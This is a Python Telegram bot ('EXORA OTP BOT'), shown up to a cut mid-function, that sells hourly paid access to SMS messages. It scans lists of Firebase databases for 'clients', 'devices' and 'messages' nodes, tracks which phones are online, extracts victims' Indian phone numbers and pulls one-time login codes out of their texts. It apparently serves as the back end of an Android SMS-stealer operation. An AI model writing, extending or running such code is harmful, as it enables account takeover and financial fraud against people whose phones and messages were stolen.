
#!/usr/bin/env python3
"""
EXORA OTP BOT — FINAL (Single File, All Fixes Applied)
"""

import os
import re
import json
import time
import asyncio
import logging
import gc
import random
from html import escape as html_escape
from collections import Counter
from datetime import datetime, timezone, timedelta
from typing import Optional, Dict, List, Tuple, Set

import aiohttp
from dotenv import load_dotenv
from sqlalchemy import (
    BigInteger, String, Boolean, DateTime, Integer, Index, select, update,
    func, and_
)
from sqlalchemy.ext.asyncio import (
    create_async_engine, async_sessionmaker, AsyncSession
)
from sqlalchemy.orm import DeclarativeBase, Mapped, mapped_column
from sqlalchemy.exc import SQLAlchemyError

from telegram import (
    Bot, Update, InlineKeyboardButton, InlineKeyboardMarkup,
)
from telegram.ext import (
    Application, CommandHandler, CallbackQueryHandler,
    MessageHandler, filters, ContextTypes,
)

# ============================================================
# ENV
# ============================================================
load_dotenv()

BOT_TOKEN = os.getenv("BOT_TOKEN", "").strip()
if not BOT_TOKEN:
    raise RuntimeError("BOT_TOKEN not set in environment (.env)")

ADMIN_IDS = [9101791807]
BOT_USERNAME = os.getenv("BOT_USERNAME", "ExoraOtpBot").strip()

DATABASE_URL = os.getenv("DATABASE_URL", "").strip()
if not DATABASE_URL:
    raise RuntimeError("DATABASE_URL not set in environment (.env)")

logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s | %(levelname)s | %(name)s | %(message)s",
)
logger = logging.getLogger("EXORA_OTP_BOT")

# ============================================================
# CONSTANTS
# ============================================================
FB_REQUEST_TIMEOUT = 10
FB_RETRY_MAX = 1
FB_RETRY_BACKOFF = 1.2
FB_CLIENTS_MAX_BYTES = 50 * 1024 * 1024
FB_MESSAGES_LIMIT = 5
MAX_FIREBASES = 40
CLEANUP_INTERVAL = 60
SMS_MONITOR_INTERVAL = 1
SMS_MONITOR_DURATION = 300
SMS_MONITOR_IDLE_TIMEOUT = 600
ADMIN_PANEL_EDIT_INTERVAL = 5

REFERRAL_HOURS = 1
REFERRAL_SECONDS = REFERRAL_HOURS * 3600

NEW_USER_FREE_MINUTES = 30
NEW_USER_FREE_SECONDS = NEW_USER_FREE_MINUTES * 60

GIFT_ACCESS_MAX_HOURS = 24 * 365

DEFAULT_PLANS = {
    "3h":  {"hours": 3,  "price": 100, "label": "3 Hours"},
    "6h":  {"hours": 6,  "price": 180, "label": "6 Hours"},
    "12h": {"hours": 12, "price": 300, "label": "12 Hours"},
    "24h": {"hours": 24, "price": 500, "label": "24 Hours"},
}

FORCE_JOIN_FILE = os.getenv("FORCE_JOIN_FILE", "force_join_channels.json")
MAINTENANCE_FILE = os.getenv("MAINTENANCE_FILE", "maintenance_mode.json")
GLOBAL_FB_FILE = os.getenv("GLOBAL_FB_FILE", "global_firebases.json")
GLOBAL_DEVICE_CACHE_FILE = os.getenv("GLOBAL_DEVICE_CACHE_FILE", "global_devices_cache.json")
CAPTCHA_STATE_FILE = os.getenv("CAPTCHA_STATE_FILE", "captcha_state.json")
SETTINGS_FILE = os.getenv("SETTINGS_FILE", "bot_settings.json")

ACCESS_CHECK_INTERVAL = 30
ADMIN_DEVICE_REFRESH_INTERVAL = 180

DEFAULT_CHANNELS = [
    {
        "id": "@exoraarmy",
        "label": "𝐄𝐗𝐎𝐑𝐀 𝐀𝐑𝐄𝐀 💸💸",
        "url": "https://t.me/exoraarmy",
    },
    {
        "id": "@ExoraEarners",
        "label": "𝐄𝐗𝐎𝐑𝐀 𝐄𝐀𝐑𝐍𝐄𝐑𝐒",
        "url": "https://t.me/ExoraEarners",
    },
]

# ============================================================
# DATABASE
# ============================================================
engine = create_async_engine(
    DATABASE_URL,
    pool_size=int(os.getenv("DB_POOL_SIZE", "5")),
    max_overflow=int(os.getenv("DB_MAX_OVERFLOW", "10")),
    pool_recycle=int(os.getenv("DB_POOL_RECYCLE", "1800")),
    pool_pre_ping=True,
    echo=False,
)
SessionLocal = async_sessionmaker(engine, expire_on_commit=False, class_=AsyncSession)


def _utcnow() -> datetime:
    return datetime.now(timezone.utc)


class Base(DeclarativeBase):
    pass


class User(Base):
    __tablename__ = "users"

    telegram_id: Mapped[int] = mapped_column(BigInteger, primary_key=True)
    username: Mapped[Optional[str]] = mapped_column(String(64), nullable=True)
    first_name: Mapped[Optional[str]] = mapped_column(String(128), nullable=True)

    registered_at: Mapped[datetime] = mapped_column(
        DateTime(timezone=True), default=_utcnow, nullable=False)
    last_active_at: Mapped[datetime] = mapped_column(
        DateTime(timezone=True), default=_utcnow, onupdate=_utcnow, nullable=False)

    trial_used: Mapped[bool] = mapped_column(Boolean, default=False, nullable=False)
    trial_started_at: Mapped[Optional[datetime]] = mapped_column(
        DateTime(timezone=True), nullable=True)
    trial_expires_at: Mapped[Optional[datetime]] = mapped_column(
        DateTime(timezone=True), nullable=True)

    is_banned: Mapped[bool] = mapped_column(Boolean, default=False, nullable=False)
    access_type: Mapped[str] = mapped_column(String(16), default="free", nullable=False)
    premium_expires_at: Mapped[Optional[datetime]] = mapped_column(
        DateTime(timezone=True), nullable=True)

    referral_access_expires_at: Mapped[Optional[datetime]] = mapped_column(
        DateTime(timezone=True), nullable=True)
    referred_by: Mapped[Optional[int]] = mapped_column(BigInteger, nullable=True)
    referral_count: Mapped[int] = mapped_column(Integer, default=0, nullable=False)

    __table_args__ = (
        Index("ix_users_username", "username"),
        Index("ix_users_is_banned", "is_banned"),
        Index("ix_users_access_type", "access_type"),
        Index("ix_users_trial_used", "trial_used"),
    )


class PaymentRequest(Base):
    __tablename__ = "payment_requests"

    id: Mapped[int] = mapped_column(Integer, primary_key=True, autoincrement=True)
    payment_id: Mapped[str] = mapped_column(String(32), unique=True, nullable=False)
    telegram_id: Mapped[int] = mapped_column(BigInteger, nullable=False)
    plan_key: Mapped[str] = mapped_column(String(16), nullable=False)
    plan_label: Mapped[str] = mapped_column(String(64), nullable=False)
    hours: Mapped[int] = mapped_column(Integer, nullable=False)
    amount: Mapped[int] = mapped_column(Integer, nullable=False)
    screenshot_file_id: Mapped[Optional[str]] = mapped_column(String(255), nullable=True)
    status: Mapped[str] = mapped_column(String(16), default="pending", nullable=False)
    created_at: Mapped[datetime] = mapped_column(
        DateTime(timezone=True), default=_utcnow, nullable=False)


async def init_db() -> None:
    try:
        async with engine.begin() as conn:
            await conn.run_sync(Base.metadata.create_all)
        logger.info("Database tables ensured (existing data preserved).")
    except SQLAlchemyError as exc:
        logger.error("Database init failed: %s", exc)
        raise


async def db_get_user(telegram_id: int) -> Optional[User]:
    async with SessionLocal() as session:
        result = await session.execute(
            select(User).where(User.telegram_id == telegram_id))
        return result.scalar_one_or_none()


async def db_upsert_user(telegram_id: int, username: Optional[str] = None,
                          first_name: Optional[str] = None) -> User:
    now = _utcnow()
    async with SessionLocal() as session:
        async with session.begin():
            result = await session.execute(
                select(User).where(User.telegram_id == telegram_id))
            user = result.scalar_one_or_none()
            if user is None:
                user = User(
                    telegram_id=telegram_id,
                    username=username,
                    first_name=first_name,
                    registered_at=now,
                    last_active_at=now,
                )
                session.add(user)
            else:
                if username is not None:
                    user.username = username
                if first_name is not None:
                    user.first_name = first_name
                user.last_active_at = now
            await session.flush()
            return user


async def db_claim_free_trial(telegram_id: int,
                               duration_seconds: int = NEW_USER_FREE_SECONDS) -> Dict:
    now = _utcnow()
    async with SessionLocal() as session:
        async with session.begin():
            result = await session.execute(
                select(User).where(User.telegram_id == telegram_id).with_for_update())
            user = result.scalar_one_or_none()
            if user is None:
                return {"success": False, "reason": "user_not_found"}
            if user.trial_used:
                return {"success": False, "reason": "trial_already_used",
                        "trial_expires_at": user.trial_expires_at}
            user.trial_used = True
            user.trial_started_at = now
            user.trial_expires_at = now + timedelta(seconds=duration_seconds)
            await session.flush()
            return {"success": True, "reason": "ok",
                    "trial_expires_at": user.trial_expires_at}


async def db_ban_user(telegram_id: int, banned: bool = True) -> bool:
    async with SessionLocal() as session:
        async with session.begin():
            result = await session.execute(
                update(User).where(User.telegram_id == telegram_id)
                .values(is_banned=banned))
            return result.rowcount > 0


async def db_grant_premium(telegram_id: int, hours: float) -> Optional[datetime]:
    now = _utcnow()
    seconds = int(hours * 3600)
    async with SessionLocal() as session:
        async with session.begin():
            result = await session.execute(
                select(User).where(User.telegram_id == telegram_id).with_for_update())
            user = result.scalar_one_or_none()
            if user is None:
                return None
            base = user.premium_expires_at
            if base is None or base < now:
                base = now
            user.premium_expires_at = base + timedelta(seconds=seconds)
            user.access_type = "premium"
            await session.flush()
            return user.premium_expires_at


async def db_revoke_premium(telegram_id: int) -> bool:
    async with SessionLocal() as session:
        async with session.begin():
            result = await session.execute(
                update(User).where(User.telegram_id == telegram_id)
                .values(premium_expires_at=None, access_type="free"))
            return result.rowcount > 0


async def db_grant_referral(telegram_id: int,
                             seconds: int = REFERRAL_SECONDS) -> Optional[datetime]:
    now = _utcnow()
    async with SessionLocal() as session:
        async with session.begin():
            result = await session.execute(
                select(User).where(User.telegram_id == telegram_id).with_for_update())
            user = result.scalar_one_or_none()
            if user is None:
                return None
            base = user.referral_access_expires_at
            if base is None or base < now:
                base = now
            user.referral_access_expires_at = base + timedelta(seconds=seconds)
            await session.flush()
            return user.referral_access_expires_at


async def db_get_stats() -> Dict[str, int]:
    async with SessionLocal() as session:
        total = (await session.execute(select(func.count()).select_from(User))).scalar() or 0
        banned = (await session.execute(
            select(func.count()).select_from(User).where(User.is_banned == True))).scalar() or 0
        trial_used = (await session.execute(
            select(func.count()).select_from(User).where(User.trial_used == True))).scalar() or 0
        now = _utcnow()
        premium_active = (await session.execute(
            select(func.count()).select_from(User).where(
                and_(User.access_type == "premium",
                     User.premium_expires_at != None,
                     User.premium_expires_at > now)))).scalar() or 0
        return {
            "total": int(total),
            "active": int(total - banned),
            "banned": int(banned),
            "trial_used": int(trial_used),
            "premium_active": int(premium_active),
        }


async def db_get_all_user_ids() -> List[int]:
    async with SessionLocal() as session:
        rows = (await session.execute(select(User.telegram_id))).scalars().all()
        return list(rows)


async def db_search_user(query: str) -> Optional[User]:
    async with SessionLocal() as session:
        q = query.strip().lstrip("@")
        if q.isdigit():
            result = await session.execute(
                select(User).where(User.telegram_id == int(q)))
            u = result.scalar_one_or_none()
            if u:
                return u
        result = await session.execute(
            select(User).where(func.lower(User.username) == q.lower()))
        return result.scalar_one_or_none()


async def db_create_payment(payment_id: str, telegram_id: int, plan_key: str,
                             plan_label: str, hours: int, amount: int,
                             screenshot_file_id: str) -> PaymentRequest:
    async with SessionLocal() as session:
        async with session.begin():
            req = PaymentRequest(
                payment_id=payment_id,
                telegram_id=telegram_id,
                plan_key=plan_key,
                plan_label=plan_label,
                hours=hours,
                amount=amount,
                screenshot_file_id=screenshot_file_id,
                status="pending",
            )
            session.add(req)
            await session.flush()
            return req


async def db_get_payment(payment_id: str) -> Optional[PaymentRequest]:
    async with SessionLocal() as session:
        result = await session.execute(
            select(PaymentRequest).where(PaymentRequest.payment_id == payment_id))
        return result.scalar_one_or_none()


async def db_update_payment_status(payment_id: str, status: str) -> bool:
    async with SessionLocal() as session:
        async with session.begin():
            result = await session.execute(
                update(PaymentRequest)
                .where(PaymentRequest.payment_id == payment_id)
                .values(status=status))
            return result.rowcount > 0


# ============================================================
# FILE HELPERS & SETTINGS
# ============================================================
def _load_required_channels():
    try:
        with open(FORCE_JOIN_FILE, "r", encoding="utf-8") as fh:
            saved = json.load(fh)
        if isinstance(saved, list):
            return [item for item in saved if isinstance(item, dict) and item.get("id")]
    except (FileNotFoundError, json.JSONDecodeError, OSError):
        pass
    return list(DEFAULT_CHANNELS)


def _save_required_channels():
    try:
        with open(FORCE_JOIN_FILE, "w", encoding="utf-8") as fh:
            json.dump(REQUIRED_CHANNELS, fh, ensure_ascii=False, indent=2)
    except OSError as exc:
        logger.warning("could not save force-join channels: %s", exc)


def _load_maintenance_mode() -> bool:
    try:
        with open(MAINTENANCE_FILE, "r", encoding="utf-8") as fh:
            saved = json.load(fh)
        return bool(saved.get("enabled", False)) if isinstance(saved, dict) else bool(saved)
    except (FileNotFoundError, json.JSONDecodeError, OSError, TypeError):
        return False


def _save_maintenance_mode():
    try:
        with open(MAINTENANCE_FILE, "w", encoding="utf-8") as fh:
            json.dump({"enabled": maintenance_mode}, fh)
    except OSError as exc:
        logger.warning("could not save maintenance mode: %s", exc)


def _load_captcha_enabled() -> bool:
    try:
        with open(CAPTCHA_STATE_FILE, "r", encoding="utf-8") as fh:
            saved = json.load(fh)
        return bool(saved.get("enabled", True)) if isinstance(saved, dict) else True
    except (FileNotFoundError, json.JSONDecodeError, OSError, TypeError):
        return True


def _save_captcha_enabled():
    try:
        with open(CAPTCHA_STATE_FILE, "w", encoding="utf-8") as fh:
            json.dump({"enabled": captcha_enabled}, fh)
    except OSError as exc:
        logger.warning("could not save captcha state: %s", exc)


def _load_global_firebases():
    try:
        with open(GLOBAL_FB_FILE, "r", encoding="utf-8") as fh:
            saved = json.load(fh)
        if not isinstance(saved, list):
            return []
        out = []
        for i, item in enumerate(saved):
            if isinstance(item, dict) and item.get("url"):
                u = str(item["url"]).strip().rstrip("/")
                while u.endswith(".json"):
                    u = u[:-5].rstrip("/")
                if "firebaseio.com" in u or "firebasedatabase.app" in u:
                    tag = str(item.get("tag") or f"FB{i + 1}")
                    out.append((u, tag))
        return out
    except Exception:
        return []


def _save_global_firebases():
    try:
        payload = [{"url": url, "tag": tag} for url, tag in global_fb_list]
        with open(GLOBAL_FB_FILE, "w", encoding="utf-8") as fh:
            json.dump(payload, fh, ensure_ascii=False, indent=2)
    except OSError as exc:
        logger.warning("could not save global firebases: %s", exc)


def _retag_global_firebases():
    global global_fb_list
    global_fb_list = [(url, f"FB{i + 1}") for i, (url, _) in enumerate(global_fb_list)]


def _load_settings() -> Dict:
    try:
        with open(SETTINGS_FILE, "r", encoding="utf-8") as fh:
            data = json.load(fh)
        if isinstance(data, dict):
            data.setdefault("upi_id", "")
            data.setdefault("qr_file_id", "")
            data.setdefault("otp_group_id", "")
            data.setdefault("plans", dict(DEFAULT_PLANS))
            return data
    except (FileNotFoundError, json.JSONDecodeError, OSError, TypeError):
        pass
    return {"upi_id": "", "qr_file_id": "", "otp_group_id": "",
            "plans": dict(DEFAULT_PLANS)}


def _save_settings():
    try:
        with open(SETTINGS_FILE, "w", encoding="utf-8") as fh:
            json.dump(BOT_SETTINGS, fh, ensure_ascii=False, indent=2)
    except OSError as exc:
        logger.warning("could not save settings: %s", exc)


REQUIRED_CHANNELS = _load_required_channels()
maintenance_mode = _load_maintenance_mode()
captcha_enabled = _load_captcha_enabled()
global_fb_list = _load_global_firebases()
BOT_SETTINGS = _load_settings()
_last_refresh_time: float = time.monotonic()

user_access_state: Dict[int, bool] = {}
verified_access_users: Set[int] = set()

_PHONE_PATTERNS = [
    re.compile(r'\b(?:\+91|91|0)?([6-9]\d{9})\b'),
    re.compile(r'\b(?:phone|mobile|number)[\s:]*([6-9]\d{9})\b', re.IGNORECASE),
    re.compile(r'[^0-9]([6-9]\d{9})[^0-9]'),
    re.compile(r'(\+91[-\s]?[6-9][0-9]{9})'),
    re.compile(r'(?:\b91)([6-9][0-9]{9})\b'),
    re.compile(r'(?:^|\s|:)([6-9][0-9]{9})(?:\s|$|\.)'),
]
_PHONE_RE = re.compile(r'(?:\+?91[-\s]?|0)?([6-9]\d{9})')
_VALID_PHONE_RE = re.compile(r'^[6-9]\d{9}$')


# ============================================================
# ACCESS HELPERS
# ============================================================
async def has_access(uid: int) -> bool:
    if uid in ADMIN_IDS:
        return True
    try:
        u = await db_get_user(uid)
        if not u or u.is_banned:
            return False
        now = _utcnow()
        if u.access_type == "premium" and u.premium_expires_at and u.premium_expires_at > now:
            return True
        if u.trial_expires_at and u.trial_expires_at > now:
            return True
        if u.referral_access_expires_at and u.referral_access_expires_at > now:
            return True
    except Exception as exc:
        logger.warning("has_access DB error: %s", exc)
    return False


def format_remaining_time(expiry: Optional[datetime]) -> str:
    if not expiry:
        return "Expired"
    now = _utcnow()
    if expiry <= now:
        return "Expired"
    remaining = int((expiry - now).total_seconds())
    hours = remaining // 3600
    minutes = (remaining % 3600) // 60
    if hours > 0 and minutes > 0:
        return f"{hours}h {minutes}m"
    if hours > 0:
        return f"{hours}h"
    return f"{minutes}m"


async def get_user_remaining_text(uid: int) -> str:
    if uid in ADMIN_IDS:
        return "Unlimited ♾️"
    u = await db_get_user(uid)
    if not u:
        return "Expired"
    now = _utcnow()
    best = None
    for exp in (u.premium_expires_at, u.trial_expires_at, u.referral_access_expires_at):
        if exp and exp > now and (best is None or exp > best):
            best = exp
    return format_remaining_time(best) if best else "Expired"


# ============================================================
# FIREBASE HELPERS (FIXED ONLINE + DEEP PHONE + NO DUPLICATES)
# ============================================================
def normalize_fb_url(url: str) -> Optional[str]:
    try:
        if not url or not isinstance(url, str):
            return None
        u = url.strip()
        if not u.startswith("http"):
            return None
        if "firebaseio.com" not in u and "firebasedatabase.app" not in u:
            return None
        u = u.rstrip("/")
        while u.endswith(".json"):
            u = u[:-5].rstrip("/")
        return u
    except Exception:
        return None


def _load_global_device_cache():
    try:
        with open(GLOBAL_DEVICE_CACHE_FILE, "r", encoding="utf-8") as fh:
            saved = json.load(fh)
        if not isinstance(saved, dict) or not isinstance(saved.get("devices"), dict):
            return {"devices": {}, "online_count": 0, "offline_count": 0,
                    "per_fb": {}, "updated_at": ""}
        saved.setdefault("per_fb", {})
        return saved
    except (FileNotFoundError, json.JSONDecodeError, OSError, TypeError):
        return {"devices": {}, "online_count": 0, "offline_count": 0,
                "per_fb": {}, "updated_at": ""}


def _save_global_device_cache(cache):
    try:
        tmp = f"{GLOBAL_DEVICE_CACHE_FILE}.tmp"
        with open(tmp, "w", encoding="utf-8") as fh:
            json.dump(cache, fh, ensure_ascii=False)
        os.replace(tmp, GLOBAL_DEVICE_CACHE_FILE)
    except OSError as exc:
        logger.warning("could not save device cache: %s", exc)


global_device_cache = _load_global_device_cache()


def fb_host_short(url: str) -> str:
    try:
        s = url.replace("https://", "").replace("http://", "")
        s = s.replace(".firebaseio.com", "").replace(".firebasedatabase.app", "")
        return s.split(".")[0][:30]
    except Exception:
        return url[:30]


def build_fb_endpoint(base_url: str, path: str = "", query: str = "") -> str:
    base = base_url.rstrip("/")
    p = (path or "").strip("/")
    q = (query or "").strip().lstrip("?")
    url = f"{base}/{p}/.json" if p else f"{base}/.json"
    if q:
        url += f"?{q}"
    return url


async def fb_get_json(session, url, *, timeout=FB_REQUEST_TIMEOUT,
                      max_bytes=FB_CLIENTS_MAX_BYTES, retries=FB_RETRY_MAX):
    last_err = ""
    for attempt in range(retries + 1):
        try:
            async with session.get(url, timeout=aiohttp.ClientTimeout(total=timeout)) as resp:
                status = resp.status
                if status == 413:
                    return None, "TOO_LARGE", "HTTP 413"
                cl = resp.headers.get("Content-Length")
                if cl and cl.isdigit() and int(cl) > max_bytes:
                    return None, "TOO_LARGE", f"CL {cl}"
                body = b""
                async for chunk in resp.content.iter_chunked(8192):
                    body += chunk
                    if len(body) > max_bytes:
                        return None, "TOO_LARGE", "too big"
                text = body.decode("utf-8", errors="ignore").strip()
                if status in (401, 403):
                    return None, "ACCESS_DENIED", f"HTTP {status}"
                if status == 404:
                    return None, "NOT_FOUND", "HTTP 404"
                if status in (408, 504):
                    last_err = f"HTTP {status}"
                    if attempt < retries:
                        await asyncio.sleep(FB_RETRY_BACKOFF ** attempt)
                        continue
                    return None, "TIMEOUT", last_err
                if status == 429 or 500 <= status < 600:
                    last_err = f"HTTP {status}"
                    if attempt < retries:
                        await asyncio.sleep(FB_RETRY_BACKOFF ** attempt)
                        continue
                    return None, "HTTP_ERROR", last_err
                if status >= 400:
                    return None, "HTTP_ERROR", f"HTTP {status}"
                if not text or text == "null":
                    return None, "EMPTY_DATA", "null/empty"
                try:
                    data = json.loads(text)
                except json.JSONDecodeError:
                    return None, "INVALID_JSON", "json decode"
                if data is None:
                    return None, "EMPTY_DATA", "null"
                return data, "SUCCESS", ""
        except asyncio.TimeoutError:
            last_err = "timeout"
            if attempt < retries:
                await asyncio.sleep(FB_RETRY_BACKOFF ** attempt)
                continue
            return None, "TIMEOUT", last_err
        except aiohttp.ClientError as e:
            last_err = f"{type(e).__name__}"
            if attempt < retries:
                await asyncio.sleep(FB_RETRY_BACKOFF ** attempt)
                continue
            return None, "CONNECTION_ERROR", last_err
        except Exception as e:
            return None, "OTHER_ERROR", str(e)[:80]
    return None, "OTHER_ERROR", last_err or "retries exhausted"


def _is_online(info) -> bool:
    if not isinstance(info, dict):
        return False
    for k in ("status", "online", "isOnline", "is_online", "active", "isActive", "state", "connection"):
        v = info.get(k)
        if isinstance(v, bool):
            return v
        if isinstance(v, (int, float)):
            return int(v) == 1
        if isinstance(v, str):
            s = v.strip().lower()
            if s in ("true", "1", "online", "active", "on", "connected", "yes"):
                return True
            if s in ("false", "0", "offline", "inactive", "off", "disconnected", "no", "dead"):
                return False
    now = time.time()
    for tk in ("lastSeen", "lastActive", "lastPing", "lastUpdate", "timestamp", "time", "lastOnline", "last_seen"):
        v = info.get(tk)
        if v is not None:
            try:
                n = float(str(v))
                if n > 1e12:
                    n /= 1000
                if n > 1e9 and (now - n) < 900:
                    return True
            except Exception:
                pass
    return False


def _get_device_name(info, cid):
    if not isinstance(info, dict):
        return cid
    for key in ("modelName", "model", "deviceName", "name"):
        v = info.get(key)
        if v and str(v).strip() and str(v) != "-":
            return str(v).strip()
    return cid


def _find_phone_deep(obj) -> str:
    if obj is None:
        return ""
    if isinstance(obj, (int, float)):
        s = str(int(obj))
        m = _PHONE_RE.search(s)
        return m.group(1) if m else ""
    if isinstance(obj, str):
        m = _PHONE_RE.search(obj)
        return m.group(1) if m else ""
    if isinstance(obj, dict):
        for k in ("mobNo", "mob_no", "mobile", "mobileNo", "phone", "phoneNumber",
                  "phone_number", "number", "simNo", "sim_number", "msisdn", "sender", "address"):
            if k in obj:
                p = _find_phone_deep(obj.get(k))
                if p:
                    return p
        for v in obj.values():
            p = _find_phone_deep(v)
            if p:
                return p
    if isinstance(obj, (list, tuple)):
        for v in obj:
            p = _find_phone_deep(v)
            if p:
                return p
    return ""


def _get_mob_no(info):
    return _find_phone_deep(info)


def _get_raw_attr(info: dict, keys: Tuple[str, ...]) -> str:
    if not isinstance(info, dict):
        return "—"
    for k in keys:
        v = info.get(k)
        if v is not None and str(v).strip() and str(v).strip() != "-":
            return str(v).strip()
    # Deep search 1 level
    for v in info.values():
        if isinstance(v, dict):
            for k in keys:
                vv = v.get(k)
                if vv is not None and str(vv).strip() and str(vv).strip() != "-":
                    return str(vv).strip()
    return "—"


def _newest_messages(msgs, limit=FB_MESSAGES_LIMIT):
    if not isinstance(msgs, dict):
        return []
    try:
        keys = sorted(msgs.keys(), key=lambda x: int(x), reverse=True)
    except (TypeError, ValueError):
        keys = list(msgs.keys())[::-1]
    return [msgs[k] for k in keys[:limit] if isinstance(msgs.get(k), dict)]


def _newest_with_keys(msgs, limit=FB_MESSAGES_LIMIT):
    if isinstance(msgs, list):
        out = []
        for i, value in list(enumerate(msgs))[-limit:][::-1]:
            if isinstance(value, dict):
                out.append((str(i), value))
        return out
    if not isinstance(msgs, dict):
        return []

    def _sort_token(k):
        s = str(k)
        try:
            return (0, int(s), "")
        except (TypeError, ValueError):
            return (1, 0, s)

    keys = sorted(msgs.keys(), key=_sort_token, reverse=True)
    out = []
    for k in keys[:limit]:
        v = msgs.get(k)
        if isinstance(v, dict):
            out.append((str(k), v))
    return out


def _extract_msg_body(m: dict) -> str:
    if not isinstance(m, dict):
        return ""
    for key in ("body", "message", "msg", "text", "content",
                "sms", "smsBody", "messageBody", "SMS", "msgBody"):
        v = m.get(key)
        if v is not None and str(v).strip():
            return str(v).strip()
    return ""


def _extract_msg_sender(m: dict) -> str:
    if not isinstance(m, dict):
        return "Unknown"
    for key in ("sender", "from", "address", "number", "phone",
                "phoneNumber", "mobile", "mobNo", "src", "originator",
                "senderNumber", "fromNumber"):
        v = m.get(key)
        if v is not None and str(v).strip():
            return str(v).strip()
    return "Unknown"


def _format_time(ts_key) -> str:
    if not ts_key:
        return "Unknown"
    try:
        s = str(ts_key).strip()
        if re.fullmatch(r'\d+', s):
            n = int(s)
            if n > 10**12:
                n = n // 1000
            elif n < 10**9:
                return s
            dt = datetime.fromtimestamp(n)
            return dt.strftime("%d-%m-%Y | %I:%M:%S %p")
        return s
    except Exception:
        return str(ts_key)


def _extract_msg_time(m: dict, fallback_key: str = "") -> str:
    if isinstance(m, dict):
        for key in ("time", "timestamp", "date", "receivedTime", "received_at",
                    "sentTime", "dateTime", "createdAt"):
            v = m.get(key)
            if v is not None and str(v).strip():
                return _format_time(v)
    if fallback_key:
        return _format_time(fallback_key)
    return "Unknown"


def _extract_otp(body: str) -> Optional[str]:
    if not body:
        return None
    text = str(body).replace("\u200b", " ").replace("\u00a0", " ")
    patterns = [
        r'\b(?:OTP|code|verification|verify|login|passcode)\D{0,20}(\d{4,8})\b',
        r'\b(\d{4,8})\b(?:\D{0,20})(?:OTP|code|verification|verify|login)\b',
    ]
    for pattern in patterns:
        match = re.search(pattern, text, re.IGNORECASE)
        if match:
            candidate = match.group(1)
            if candidate and candidate.isdigit() and 4 <= len(candidate) <= 8:
                return candidate
    return None


def _otp_short_message(sender: str, body: str) -> str:
    parts = [part for part in re.split(r"[-_\s]+", str(sender)) if part]
    brand = "SMS"
    for part in parts:
        p = part.strip()
        if len(p) >= 3 and p.upper() not in ("S", "VM", "MSG", "SMS"):
            brand = p
            break
    return f"{brand.title()} login code received."


def _extract_number(sender: str) -> str:
    if not sender:
        return ""
    digits = re.sub(r'\D', '', sender)
    if len(digits) >= 10:
        return digits[-10:]
    return ""


def extract_phone_from_messages(msgs) -> Optional[str]:
    try:
        if not isinstance(msgs, dict):
            return None
        counts = Counter()
        for m in _newest_messages(msgs, limit=15):
            if not isinstance(m, dict):
                continue
            text = _extract_msg_body(m)
            for pat in _PHONE_PATTERNS:
                for num in pat.findall(text):
                    d = re.sub(r'\D', '', num)
                    if len(d) == 10 and d[0] in '6789':
                        counts[d] += 1
                    elif len(d) == 12 and d.startswith('91') and d[2] in '6789':
                        counts[d[2:]] += 1
        return counts.most_common(1)[0][0] if counts else None
    except Exception:
        return None


# ============================================================
# FIREBASE FETCH
# ============================================================
async def _try_fetch_clients(session, fb_url: str):
    data, status, _ = await fb_get_json(session, build_fb_endpoint(fb_url, ""))
    if status == "SUCCESS" and isinstance(data, dict):
        clients = None
        if isinstance(data.get("clients"), dict):
            clients = data["clients"]
        elif isinstance(data.get("devices"), dict):
            clients = data["devices"]
        messages = data.get("messages") if isinstance(data.get("messages"), dict) else {}
        if isinstance(clients, dict) and clients:
            return clients, messages
    (cdata, cst, _), (ddata, dst, _) = await asyncio.gather(
        fb_get_json(session, build_fb_endpoint(fb_url, "clients"),
                    max_bytes=FB_CLIENTS_MAX_BYTES, retries=0),
        fb_get_json(session, build_fb_endpoint(fb_url, "devices"),
                    max_bytes=FB_CLIENTS_MAX_BYTES, retries=0),
    )
    if cst == "SUCCESS" and isinstance(cdata, dict) and cdata:
        return cdata, {}
    if dst == "SUCCESS" and isinstance(ddata, dict) and ddata:
        return ddata, {}
    return {}, {}


async def _fetch_phone_lookup(session, fb_url: str, cid: str):
    try:
        murl = build_fb_endpoint(fb_url, f"messages/{cid}",
                                 query='orderBy="$key"&limitToLast=15')
        fetched, status, _ = await fb_get_json(
            session, murl, max_bytes=FB_CLIENTS_MAX_BYTES,
            timeout=min(FB_REQUEST_TIMEOUT, 4), retries=0)
        if status == "SUCCESS" and isinstance(fetched, dict):
            return cid, extract_phone_from_messages(fetched)
    except Exception:
        pass
    return cid, None


async def fetch_devices_from_one(fb_url: str, fb_tag: str,
                                 only_online: bool = True,
                                 prefetched=None) -> Dict[str, dict]:
    session = aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=FB_REQUEST_TIMEOUT))
    result = {}
    try:
        clients, messages_node = prefetched or await _try_fetch_clients(session, fb_url)
        if not clients:
            return {}
        phone_lookups = {}
        lookup_ids = [
            str(cid) for cid, info in clients.items()
            if isinstance(info, dict)
            and (not only_online or _is_online(info))
            and not _get_mob_no(info)
            and not isinstance(messages_node.get(cid), dict)
        ][:50]
        if lookup_ids:
            lookup_results = await asyncio.gather(*[
                _fetch_phone_lookup(session, fb_url, cid) for cid in lookup_ids
            ], return_exceptions=True)
            phone_lookups = {
                cid: phone for result in lookup_results
                if isinstance(result, tuple)
                for cid, phone in [result]
                if phone
            }
        for cid, info in clients.items():
            try:
                if not isinstance(info, dict):
                    continue
                cid_s = str(cid).strip()
                if not cid_s or cid_s.lower() in ("null", "undefined", "none"):
                    continue
                is_online = _is_online(info)
                if only_online and not is_online:
                    continue
                if not only_online and is_online:
                    continue
                phone = _get_mob_no(info)
                if not phone:
                    m_data = messages_node.get(cid) if isinstance(messages_node, dict) else None
                    if not isinstance(m_data, dict):
                        ext = phone_lookups.get(str(cid))
                        if ext:
                            phone = ext
                    if isinstance(m_data, dict) and m_data:
                        ext = extract_phone_from_messages(m_data)
                        if ext:
                            phone = ext
                # Skip fake/promo entries without a valid 10-digit Indian phone
                if not phone or not _VALID_PHONE_RE.fullmatch(phone):
                    continue
                prefixed_id = f"{fb_tag}|{cid_s}"
                result[prefixed_id] = {
                    "name": _get_device_name(info, cid_s),
                    "phone": phone,
                    "raw": info,
                    "online": is_online,
                    "fb_url": fb_url,
                    "fb_tag": fb_tag,
                    "real_cid": cid_s,
                }
            except Exception:
                continue
        return result
    finally:
        try:
            await session.close()
        except Exception:
            pass


async def fetch_counts_from_one(fb_url: str, fb_tag: str, prefetched=None) -> Tuple[int, int]:
    session = aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=FB_REQUEST_TIMEOUT))
    online = 0
    offline = 0
    try:
